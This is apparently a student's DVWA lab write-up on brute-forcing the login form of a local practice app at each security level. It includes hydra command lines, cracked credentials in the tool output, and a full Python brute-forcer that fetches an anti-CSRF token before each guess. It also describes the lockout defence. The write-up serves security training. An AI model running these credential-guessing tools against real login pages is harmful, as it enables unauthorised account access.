# DVWA - Brute Force

Password cracking is the process of recovering passwords from data that has been stored in or transmitted by a computer system. A common approach is to repeatedly try guesses for the password. Users often choose weak passwords. Examples of insecure choices include single words found in dictionaries, family names, any too short password (usually thought to be less than 6 or 7 characters), or predictable patterns (e.g. alternating vowels and consonants, which is known as leetspeak, so "password" becomes "p@55w0rd"). Creating a targeted wordlists, which is generated towards the target, often gives the highest success rate. There are public tools out there that will create a dictionary based on a combination of company websites, personal social networks and other common information (such as birthdays or year of graduation). A last resort is to try every possible password, known as a brute force attack. In theory, if there is no limit to the number of attempts, a brute force attack will always be successful since the rules for acceptable passwords must be publicly known; but as the length of the password increases, so does the number of possible passwords making the attack time longer.

**Objective:** get all users' passwords

## Security Level: Low

[text](Brute_Force.md)

The developer has completely missed out any protections methods, allowing for anyone to try as many times as they wish, to login to any user without any repercussions.

We will use hydra to brute force the web app and get all the passwords. The first step is to get the session cookie.

```
GET /vulnerabilities/brute/?username=admin&password=pass&Login=Login HTTP/1.1
Host: localhost:4280
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: http://localhost:4280/vulnerabilities/brute/
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=57c59114fe4e7a95375af4b56a1e6633; security=low
Connection: keep-alive
```

We pass the url, port, session cookie, response on failure, and service to Hydra. Additionally, we pass in a wordlist of usernames and passwords.

> For simplicity, the username wordlist contains all the 5 users in the database. Typically, we would pass a comprehensive wordlist like `rockyou.txt` (10+ million lines, would take a long time) or run CeWL (Custom Word List generator; spiders the target website and scrapes every unique word it finds to create a custom dictionary) to generate a viable wordlist. 

```
$ hydra -L usernames.txt -P ./10k-most-common.txt -s 4280 127.0.0.1 http-get-form "/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:F=Username and/or password incorrect:H=Cookie: PHPSESSID=57c59114fe4e7a95375af4b56a1e6633; security=low"
Hydra v9.2 (c) 2021 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-02-13 23:16:48
[DATA] max 16 tasks per 1 server, overall 16 tasks, 50000 login tries (l:5/p:10000), ~3125 tries per task
[DATA] attacking http-get-form://127.0.0.1:4280/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:F=Username and/or password incorrect:H=Cookie: PHPSESSID=57c59114fe4e7a95375af4b56a1e6633; security=low
[4280][http-get-form] host: 127.0.0.1   login: admin   password: password
[4280][http-get-form] host: 127.0.0.1   login: pablo   password: letmein
[4280][http-get-form] host: 127.0.0.1   login: smithy   password: password
[4280][http-get-form] host: 127.0.0.1   login: 1337   password: charley
[4280][http-get-form] host: 127.0.0.1   login: gordonb   password: abc123
1 of 1 target successfully completed, 5 valid passwords found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-02-13 23:17:46
(base) dman4703@DMAN:~/DVWA-PenTest-Labs$ 
```

Using the found password for admin, we are able to login:

![alt text](pics/bf_lowSec2.png)

## Security Level: Medium

This stage adds a sleep on the failed login screen. This mean when you login incorrectly, there will be an extra two second wait before the page is visible. This will only slow down the amount of requests which can be processed a minute, making it longer to brute force.

Since the only thing that changed is the extra wait time, we can use the same method as for low security. While we probably cannot 'skip' the wait time (probably happens on the server), we can use multi-threading to send multiple requests at the same time, thereby mitigating the delay. However, there may be PHP Session Locking, which would effectively neutralize an attempt at parallelism.

```
hydra -L usernames.txt -P ./10k-most-common.txt -t 10 -s 4280 127.0.0.1 http-get-form "/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:F=Username and/or password incorrect:H=Cookie: PHPSESSID=57c59114fe4e7a95375af4b56a1e6633; security=medium"
```

## Security Level: High

There has been an "anti Cross-Site Request Forgery (CSRF) token" used. There is a old myth that this protection will stop brute force attacks. This is not the case. This level also extends on the medium level, by waiting when there is a failed login but this time it is a random amount of time between two and four seconds. The idea of this is to try and confuse any timing predictions.

The CSRF Token makes it hard to use `hydra`. We use a simple Python script instead (since it can parse the token on each attack).

> Out of essence of time, the password word list was reduced to the set of user passwords.

```python
import requests
from bs4 import BeautifulSoup
import time
import sys

# --- CONFIGURATION ---
TARGET_URL = "http://127.0.0.1:4280/vulnerabilities/brute/"
USERNAME_FILE = "usernames.txt"
PASSWORD_FILE = "passwords.txt"

COOKIE_VALUE = "57c59114fe4e7a95375af4b56a1e6633" 

headers = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
    'Referer': TARGET_URL
}

cookies = {
    'PHPSESSID': COOKIE_VALUE,
    'security': 'high'
}

def get_csrf_token(session):
    """
    Fetches the page to extract the Anti-CSRF token (user_token).
    This token is unique per request.
    """
    try:
        response = session.get(TARGET_URL, cookies=cookies, headers=headers, timeout=10)
        soup = BeautifulSoup(response.text, 'html.parser')
        token_input = soup.find('input', {'name': 'user_token'})
        
        if token_input:
            return token_input['value']
        return None
    except requests.RequestException:
        return None

def attack():
    # Load Wordlists
    try:
        with open(USERNAME_FILE, 'r') as u_file:
            usernames = [line.strip() for line in u_file if line.strip()]
        with open(PASSWORD_FILE, 'r', encoding='latin-1') as p_file:
            passwords = [line.strip() for line in p_file if line.strip()]
    except FileNotFoundError as e:
        print(f"[!] Error: {e}")
        sys.exit(1)

    print(f"[*] Loaded {len(usernames)} users and {len(passwords)} passwords.")

    session = requests.Session()

    # Loop through users
    for user in usernames:
        print(f"--- Attacking User: {user} ---")
        
        # Loop through passwords
        for password in passwords:
            # 1. Get Fresh CSRF Token 
            token = get_csrf_token(session)
            
            if not token:
                print("[-] Failed to get CSRF token. Check session ID or server status.")
                # Wait a bit before retrying to avoid hammering if server is down
                time.sleep(5) 
                continue

            # 2. Prepare Payload
            params = {
                'username': user,
                'password': password,
                'Login': 'Login',
                'user_token': token
            }

            try:
                # 3. Send Request
                response = session.get(TARGET_URL, params=params, cookies=cookies, headers=headers)
                
                # 4. Analyze Response
                if "Welcome to the password protected area" in response.text:
                    print(f"\n[!!!] SUCCESS! Credential Found: {user}:{password}")
                    # Remove this break if you want to keep finding passwords for other users
                    # But for now, let's break to the next user
                    break 

            except requests.RequestException as e:
                print(f"[!] Network Error: {e}")

    print("\n[*] Attack Finished.")

if __name__ == "__main__":
    attack()
```

```
$ python bruteforce.py 
[*] Loaded 5 users and 4 passwords.
--- Attacking User: admin ---

[!!!] SUCCESS! Credential Found: admin:password
--- Attacking User: pablo ---

[!!!] SUCCESS! Credential Found: pablo:letmein
--- Attacking User: smithy ---

[!!!] SUCCESS! Credential Found: smithy:password
--- Attacking User: 1337 ---

[!!!] SUCCESS! Credential Found: 1337:charley
--- Attacking User: gordonb ---

[!!!] SUCCESS! Credential Found: gordonb:abc123

[*] Attack Finished.
```

## Security Level: Impossible

Brute force (and user enumeration) should not be possible in the impossible level. The developer has added a "lock out" feature, where if there are five bad logins within the last 15 minutes, the locked out user cannot log in. If the locked out user tries to login, even with a valid password, it will say their username or password is incorrect. This will make it impossible to know if there is a valid account on the system, with that password, and if the account is locked.

> This can cause a "Denial of Service" (DoS), by having someone continually trying to login to someone's account. This level would need to be extended by blacklisting the attacker (e.g. IP address, country, user-agent).

